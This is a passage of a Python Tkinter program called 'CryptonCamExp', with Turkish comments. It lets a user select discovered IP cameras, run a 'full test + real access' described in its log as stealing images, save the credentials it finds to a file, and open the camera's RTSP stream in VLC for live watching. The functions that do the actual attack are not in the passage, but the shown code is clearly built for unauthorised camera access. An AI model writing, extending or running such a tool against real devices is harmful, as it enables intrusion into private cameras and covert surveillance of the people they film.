        """Tabloda çift tıklanınca tek cihaza odaklı tam test + erişim."""
        saved = self.scanning
        self.scanning = True
        brand = detect_brand(ip, port, https=(port == 443))
        self._test_device(ip, port, brand)
        if not saved:
            self.scanning = False

    def grab_selected(self):
        """Listeden seçili cihaza tam test + gerçek erişim uygular."""
        sel = self.tree.selection()
        if not sel:
            messagebox.showinfo("Bilgi", "Önce listeden bir cihaz satırı "
                                         "seçin.")
            return
        ip, port, brand, _ = self.tree.item(sel[0], "values")
        self.log(f"🎯 {ip}:{port} seçildi → tam test + görüntü çalma...")
        threading.Thread(target=self._full_test, args=(ip, int(port)),
                         daemon=True).start()

    # ---------------- CANLI İZLEME (VLC) -----------------
    def _ensure_vlc(self):
        """VLC kurulu değilse otomatik kurar (Kali/Debian)."""
        if shutil.which("vlc"):
            return True
        self.log("📦 VLC bulunamadı → otomatik kuruluyor (apt)...")
        apt = shutil.which("apt-get") or shutil.which("apt")
        if not apt:
            self.log("❌ apt bulunamadı; VLC'yi elle kurun: "
                     "sudo apt install -y vlc")
            return False
        try:
            subprocess.run([apt, "install", "-y", "vlc"], timeout=600,
                           stdout=subprocess.DEVNULL,
                           stderr=subprocess.DEVNULL)
        except Exception as e:
            self.log(f"❌ VLC kurulum hatası: {e}")
            return False
        if shutil.which("vlc"):
            self.log("✅ VLC kuruldu.")
            return True
        self.log("❌ VLC kurulumu doğrulanamadı.")
        return False

    def _launch_vlc(self, ip, url):
        if not self._ensure_vlc():
            return
        self.log(f"▶ {ip} → VLC ile canlı izleme başlatılıyor: {url}")
        try:
            subprocess.Popen(["vlc", "--rtsp-tcp", url],
                             stdout=subprocess.DEVNULL,
                             stderr=subprocess.DEVNULL)
        except Exception as e:
            self.log(f"❌ VLC başlatılamadı: {e}")

    def watch_selected(self):
        """Seçili kamerayı VLC üzerinden canlı izler.
        URL yoksa önce tam test çalıştırıp erişimi elde etmeye çalışır."""
        sel = self.tree.selection()
        if not sel:
            messagebox.showinfo("Bilgi", "Önce listeden bir cihaz satırı "
                                         "seçin.")
            return
        ip, port, brand, _ = self.tree.item(sel[0], "values")

        def _worker():
            if ip not in self.rtsp_urls:
                self.log(f"ℹ {ip} için akış URL'si yok → önce tam test "
                         f"çalıştırılıyor...")
                self._full_test(ip, int(port))
            if ip in self.rtsp_urls:
                self.root.after(0, lambda: self._launch_vlc(ip,
                                                            self.rtsp_urls[ip]))
            else:
                self.log(f"✖ {ip} için canlı akış erişimi sağlanamadı.")

        threading.Thread(target=_worker, daemon=True).start()

    def _report_cred(self, ip, port, text):
        entry = (f"=== CRYPTON BULGU ===\n"
                 f"Hedef   : {ip}:{port}\n"
                 f"Sonuç   : {text}\n"
                 f"Zaman   : {time.strftime('%Y-%m-%d %H:%M:%S')}\n"
                 + "-" * 45)

        def _app():
            self.creds_box.configure(state="normal")
            self.creds_box.insert("end", entry + "\n")
            self.creds_box.see("end")
            self.creds_box.configure(state="disabled")
        self.root.after(0, _app)
        try:
            with open(CREDS_FILE, "a", encoding="utf-8") as fh:
                fh.write(entry + "\n")
        except Exception:
            pass


if __name__ == "__main__":
    root = tk.Tk()
    app = CryptonCamExp(root)
    root.mainloop()
